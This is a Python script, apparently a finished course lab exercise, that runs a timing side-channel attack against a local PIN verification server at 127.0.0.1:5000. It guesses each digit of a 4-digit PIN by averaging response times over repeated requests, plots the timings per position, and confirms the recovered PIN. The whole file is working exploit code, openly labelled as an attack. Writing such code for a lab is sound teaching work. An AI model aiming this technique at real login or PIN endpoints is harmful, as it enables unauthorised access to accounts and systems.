import sys
import time
import requests

# Target configuration
URL = "http://127.0.0.1:5000/verify"
STUDENT_ID = "152"  # TODO: Put your student id (last 3 digits)
HEADERS = {"X-Student-ID": STUDENT_ID, "Content-Type": "application/json"}

# Attack configuration parameters
PIN_LENGTH = 4
SAMPLES_PER_GUESS = 5  # Number of samples per digit to average out noise
DIGITS = "0123456789"


def measure_response_time(candidate_pin: str) -> float:
  """Sends a request to the target server and returns the elapsed time in milliseconds."""
  start_time = time.perf_counter()
  try:
    response = requests.post(
        URL, json={"pin": candidate_pin}, headers=HEADERS, timeout=5
    )
    elapsed_ms = (time.perf_counter() - start_time) * 1000
    return elapsed_ms, response.status_code
  except requests.RequestException as e:
    print(f"\n[!] Error connecting to target server: {e}")
    sys.exit(1)


def get_average_timing(candidate_pin: str, samples: int) -> tuple[float, bool]:
  """Averages response times across multiple samples to smooth out system noise."""
  
  # TODO: Request sample number of times and return average elapsed time and whether the request was a success

  total_time = 0.0
  success = False
  for _ in range(samples):
      elapsed, status = measure_response_time(candidate_pin)
      total_time += elapsed
      
      if status == 200:
          success = True
  
  avg_time = total_time / samples
  return avg_time, success


def recover_secret_pin():
  print("=" * 60)
  print(f" Starting Timing Attack Exploit against {URL}")
  print(f" Target Student ID : {STUDENT_ID}")
  print(f" Samples per guess : {SAMPLES_PER_GUESS}")
  print("=" * 60 + "\n")
  
  known_prefix = ""

  # TODO: Use the methods to build up the secret pin

  timing_data = {}
  for pos in range(PIN_LENGTH):
      print(f"\n Checking position {pos + 1}")
      timing_data[pos] = {}
      pos_success = False
      max_time = -1
      correct_pin = "0"
      for digit in DIGITS:
          candidate = known_prefix + digit + "0" * (PIN_LENGTH - 1 - pos)
          avg_time, is_success = get_average_timing(candidate, SAMPLES_PER_GUESS)
          timing_data[pos][digit] = avg_time
          
          print(f"  Testing '{candidate}': {avg_time:.2f} ms")
          
          if is_success:
              pos_success = True
              correct_pin = digit 
          
          if avg_time > max_time:
              max_time = avg_time
              if not pos_success: 
                  correct_pin = digit
              
      if pos_success:
          known_prefix = known_prefix + correct_pin
          print(f"Successfully found PIN: {known_prefix}")
          break
          
      if len(known_prefix) < pos + 1:
          known_prefix += correct_pin
          print(f"Correct pin for position {pos + 1}: {correct_pin}")

  import matplotlib.pyplot as plt
  for plot_pos, data in timing_data.items():
      if not data: continue
      digits = list(data.keys())
      times = list(data.values())
      
      plt.figure(figsize=(10, 6))
      plt.bar(digits, times, color='#5c92f7')
      plt.xlabel('Candidate PIN')
      plt.ylabel('Average Response Time (ms)')
      plt.title(f'Time Analysis for Position {plot_pos + 1}')
      plt.grid(axis='y', linestyle='--', alpha=0.7)
      plt.savefig(f'Position_{plot_pos + 1}.png')
      plt.close()


  # Final verification check
  print("[*] Verifying recovered PIN with server...")
  avg_time, is_success = get_average_timing(known_prefix, samples=1)
  if is_success:
    print("\n" + "=" * 60)
    print(f"[+] VERIFIED! Recovered PIN: {known_prefix}")
    print("=" * 60)
  else:
    print("\n[-] Failed to verify recovered PIN. Consider increasing SAMPLES_PER_GUESS.")


if __name__ == "__main__":
  recover_secret_pin()